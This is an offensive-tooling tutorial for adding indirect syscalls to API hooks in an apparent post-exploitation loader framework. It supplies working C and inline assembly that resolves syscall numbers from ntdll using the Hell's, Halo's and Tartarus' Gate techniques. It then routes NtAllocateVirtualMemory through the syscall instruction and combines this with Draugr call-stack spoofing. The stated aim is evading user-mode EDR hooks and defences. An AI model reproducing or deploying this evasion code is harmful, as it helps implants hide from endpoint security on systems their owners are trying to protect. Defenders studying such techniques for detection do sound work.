# Indirect Syscalls

If you fancy leveraging (indirect) syscalls in your hooks, then we can integrate a codebase such as [RecycledGate](https://github.com/thefLink/RecycledGate) by [thefLink](https://x.com/thefLinkk).  First, create _syscalls.h_ to act as an interface:

```c
typedef struct {
    PVOID gate;
    DWORD ssn;
} SYSCALL;

BOOL resolve_syscall ( SYSCALL * syscall, PVOID ntdll, PVOID fn );
void prepare_syscall ( );
NTSTATUS do_syscall  ( );
```

syscalls.h

Then create _syscalls.c_ with the implementations:

```c
#include <windows.h>
#include "syscalls.h"
#include "tcg.h"

#define STUB_SIZE 32

#define UP   -STUB_SIZE
#define DOWN  STUB_SIZE

#define DEREF8(ptr) * ( ( PBYTE ) ptr )

/**
 * Get the SSN and address of the syscall instruction
 * for a given Nt* function
 */
BOOL resolve_syscall ( SYSCALL * syscall, PVOID ntdll, PVOID fn )
{
    /* parse headers */
    IMAGE_DOS_HEADER       * dos_header = ( IMAGE_DOS_HEADER * ) ntdll;
    IMAGE_NT_HEADERS       * nt_headers = ( IMAGE_NT_HEADERS * ) ( ( PBYTE ) ntdll + dos_header->e_lfanew );
    IMAGE_EXPORT_DIRECTORY * export_dir = ( IMAGE_EXPORT_DIRECTORY * ) ( ( PBYTE ) ntdll + nt_headers->OptionalHeader.DataDirectory[ 0 ].VirtualAddress );

    PDWORD addr_of_funcs = ( PDWORD ) ( ( PBYTE ) ntdll + export_dir->AddressOfFunctions );
    PWORD  addr_of_ords  = ( PWORD  ) ( ( PBYTE ) ntdll + export_dir->AddressOfNameOrdinals );

    /* init variables */
    PVOID stub     = fn, gate = NULL;
    DWORD ssn      = 0;
    WORD  idx_stub = 0, idx_name = 0;
    BOOL  hooked   = FALSE;

    for ( idx_stub = 0; idx_stub < STUB_SIZE; idx_stub++ )
    {
        /* e9 is a JMP */
        if ( DEREF8 ( stub + idx_stub ) == 0xe9 )
        {
            /* syscall is hooked */
            hooked = TRUE;
            break;
        }

        /* c3 is a RET */
        if ( DEREF8 ( stub + idx_stub ) == 0xc3 )
        {
            /* we've gone too far :( */
            return FALSE;
        }

        /*
        * 4c8bd1          mov     r10, rcx
        * b8??000000      mov     eax, ??
        */

        if ( DEREF8 ( stub + idx_stub     ) == 0x4c &&
             DEREF8 ( stub + idx_stub + 1 ) == 0x8b &&
             DEREF8 ( stub + idx_stub + 2 ) == 0xd1 &&
             DEREF8 ( stub + idx_stub + 3 ) == 0xb8 &&
             DEREF8 ( stub + idx_stub + 6 ) == 0x00 &&
             DEREF8 ( stub + idx_stub + 7 ) == 0x00 )
        {
            BYTE low  = DEREF8 ( stub + 4 + idx_stub );
            BYTE high = DEREF8 ( stub + 5 + idx_stub );

            ssn = ( high << 8 ) | low;

            break;
        }
    }

    if ( hooked )
    {
        /* check neighbouring functions */
        for ( idx_name = 1; idx_name <= export_dir->NumberOfFunctions; idx_name++ )
        {
            /* check next one down */
            if ( ( PBYTE ) stub + idx_name * DOWN < ( ( PBYTE ) ntdll + addr_of_funcs [ addr_of_ords [ export_dir->NumberOfFunctions - 1 ] ] ) )
            {
                if ( DEREF8 ( stub + idx_name * DOWN     ) == 0x4c &&
                     DEREF8 ( stub + 1 + idx_name * DOWN ) == 0x8b &&
                     DEREF8 ( stub + 2 + idx_name * DOWN ) == 0xd1 &&
                     DEREF8 ( stub + 3 + idx_name * DOWN ) == 0xb8 &&
                     DEREF8 ( stub + 6 + idx_name * DOWN ) == 0x00 &&
                     DEREF8 ( stub + 7 + idx_name * DOWN ) == 0x00 )
                {
                    BYTE low  = DEREF8 ( stub + 4 + idx_name * DOWN );
                    BYTE high = DEREF8 ( stub + 5 + idx_name * DOWN );

                    ssn  = ( high << 8 ) | ( low - idx_name );
                    stub = ( PVOID ) ( ( PBYTE ) stub + idx_name * DOWN );

                    break;
                }
            }

            /* check next one up */
            if ( ( PBYTE ) stub + idx_name * UP > ( ( PBYTE ) ntdll + addr_of_funcs [ addr_of_ords [ 0 ] ] ) )
            {
                if ( DEREF8 ( stub + idx_name * UP     ) == 0x4c &&
                     DEREF8 ( stub + 1 + idx_name * UP ) == 0x8b &&
                     DEREF8 ( stub + 2 + idx_name * UP ) == 0xd1 &&
                     DEREF8 ( stub + 3 + idx_name * UP ) == 0xb8 &&
                     DEREF8 ( stub + 6 + idx_name * UP ) == 0x00 &&
                     DEREF8 ( stub + 7 + idx_name * UP ) == 0x00 )
                {
                    BYTE low  = DEREF8 ( stub + 4 + idx_name * UP );
                    BYTE high = DEREF8 ( stub + 5 + idx_name * UP );

                    ssn  = ( high << 8 ) | ( low + idx_name );
                    stub = ( PVOID ) ( ( PBYTE ) stub + idx_name * UP );

                    break;
                }
            }
        }
    }

    if ( stub && ssn )
    {
        /* search for the syscall; ret */
        for ( idx_stub = 0; idx_stub < STUB_SIZE; idx_stub++ )
        {
            /*
            * 0f05            syscall
            * c3              ret
            */

            if ( DEREF8 ( stub + idx_stub     ) == 0x0f &&
                 DEREF8 ( stub + idx_stub + 1 ) == 0x05 &&
                 DEREF8 ( stub + idx_stub + 2 ) == 0xc3 )
            {
                gate = ( LPVOID ) ( ( PBYTE ) stub + idx_stub );
                break;
            }
        }
    }

    if ( gate == NULL || ssn == 0 ) {
        return FALSE;
    }

    /* set syscall */
    syscall->gate = gate;
    syscall->ssn  = ssn;

    return TRUE;
}

/**
 * Prepare registers for syscall
 */
void __attribute__ ( ( naked ) ) prepare_syscall ( )
{
    __asm__ __volatile__ (
        ".intel_syntax noprefix;"
        "xor r11, r11;"
        "xor r10, r10;"
        "mov r11, rcx;"
        "mov r10, rdx;"
        "ret;"
        ".att_syntax prefix;"
    );
}

/**
 * Perform the syscall
 */
NTSTATUS __attribute__ ( ( naked ) ) do_syscall ( )
{
    __asm__ __volatile__ (
        ".intel_syntax noprefix;"
        "push r10;"
        "xor rax, rax;"
        "mov r10, rcx;"
        "mov eax, r11d;"
        "ret;"
        ".att_syntax prefix;"
    );
}
```

syscalls.c

The _resolve_syscall_ function takes NTDLL's base address and the pointer to an Nt function.  It uses the Hell's/Halo's/Tartarus' Gate techniques to walk the stub(s) to find both the SSN of the system call, and the address of the syscall instruction.

Add an include for _syscalls.h_ inside _hooks.c_ and refactor your hook functions as necessary.  The following is an example of how to perform an indirect syscall to NtAllocateVirtualMemory within the VirtualAlloc hook:

```c
#include "syscalls.h"

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc ( LPVOID, SIZE_T, DWORD, DWORD );

#define NTDLL_HASH                   0x3CFA685D
#define NTALLOCATEVIRTUALMEMORY_HASH 0xD33BCABD

LPVOID WINAPI _VirtualAlloc ( LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect )
{
    // get the base address of NTDLL
    PVOID ntdll = findModuleByHash ( NTDLL_HASH );

    // get a pointer to NtAllocateVirtualMemory
    PVOID ntavm = findFunctionByHash ( ntdll, NTALLOCATEVIRTUALMEMORY_HASH );

    SYSCALL syscall = { 0 };

    // try to resolve the SSN & syscall address
    if ( ! resolve_syscall ( &syscall, ntdll, ntavm ) ) {
        return NULL;
    }

    // prep the syscall
    prepare_syscall ( syscall.ssn, syscall.gate );

    // perform the syscall
    do_syscall ( ( HANDLE ) ( -1 ), &lpAddress, ( ULONG_PTR ) ( 0 ),  &dwSize, flAllocationType, flProtect );

    // return the result
    return lpAddress;
}
```

The final steps are to build the syscalls COFF in your _Makefile_:

```bash
$(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/syscalls.c -o bin/syscalls.x64.o
```

And merge that into the PICO in _pico.spec_.

All this is good for avoiding any user mode hooks, but we are losing out on the spoofed call stacks.  Realistically, you would probably only need one or the other depending on the defence you're against, but what if you need indirect syscalls WITH a spoofed call stack?  Well, that's possible too.

The Draugr assembly stub already has the required code to accommodate making a syscall:

```
; ----------------------------------------------------------------------
; Syscall stuff. Shouldn't affect performance even if a syscall isnt made
; ----------------------------------------------------------------------
mov r10, rcx
mov rax, [ rdi + 72 ]
```

Where `rdi + 72` corresponds to the _Ssn_ field on the `DRAUGR_PARAMETERS` struct that's passed to the stub:

```c
typedef struct {
    PVOID Fixup;                            // 0
    PVOID OriginalReturnAddress;            // 8
    PVOID Rbx;                              // 16
    PVOID Rdi;                              // 24
    PVOID BaseThreadInitThunkStackSize;     // 32
    PVOID BaseThreadInitThunkReturnAddress; // 40
    PVOID TrampolineStackSize;              // 48
    PVOID RtlUserThreadStartStackSize;      // 56
    PVOID RtlUserThreadStartReturnAddress;  // 64
    PVOID Ssn;                              // 72
    PVOID Trampoline;
    PVOID Rsi;
    PVOID R12;
    PVOID R13;
    PVOID R14;
    PVOID R15;
} DRAUGR_PARAMETERS;
```

So, to push an indirect syscall via Draugr, all we need to do is give it the SSN and gate address as provided by RecycledGate.  First, update the `FUNCTION_CALL` struct in _spoof.h_ to add an _ssn_ field.

```c
typedef struct {
    PVOID     ptr;
    DWORD     ssn;  // add this
    int       argc;
    ULONG_PTR args [ 10 ];
} FUNCTION_CALL;
```

Then in _spoof.c_, add a DWORD parameter to the _draugr_wrapper_ function.

```c
ULONG_PTR draugr_wrapper ( PVOID function, DWORD ssn, ... etc ... )
```

And then set that value on the DRAUGR_PARAMETERS struct.

```c
DRAUGR_PARAMETERS draugr_params = { 0 };

if ( ssn ) {
    draugr_params.Ssn = ( PVOID ) ( ULONG_PTR ) ssn;
}

...
```

Finally, in the _spoof_call_ function, update every call to _draugr_wrapper_ to pass the SSN provided by the function call.

```c
ULONG_PTR spoof_call ( FUNCTION_CALL * call )
{
    if ( call->argc == 0 ) {
        return draugr_wrapper ( call->ptr, call->ssn, ... etc ... )
```

Within the hook functions, your calls can now look like this:

```c
LPVOID WINAPI _VirtualAlloc ( LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect )
{
    PVOID ntdll = findModuleByHash   ( NTDLL_HASH );
    PVOID ntavm = findFunctionByHash ( ntdll, NTALLOCATEVIRTUALMEMORY_HASH );

    SYSCALL syscall = { 0 };

    if ( ! resolve_syscall ( &syscall, ntdll, ntavm ) ) {
        /*
        * instead of returning NULL, maybe
        * fall back to spoofing a call to
        * directly to VirtualAlloc
        */
        return NULL;
    }

    FUNCTION_CALL call = { 0 };

    call.ptr  = syscall.gate; /* address of syscall instruction */
    call.ssn  = syscall.ssn;  /* the syscall ssn */
    call.argc = 6;

    call.args [ 0 ] = spoof_arg ( ( HANDLE ) ( -1 ) );
    call.args [ 1 ] = spoof_arg ( &lpAddress );
    call.args [ 2 ] = spoof_arg ( 0 );
    call.args [ 3 ] = spoof_arg ( &dwSize );
    call.args [ 4 ] = spoof_arg ( flAllocationType );
    call.args [ 5 ] = spoof_arg ( flProtect );

    spoof_call ( &call );

    return lpAddress;
}
```
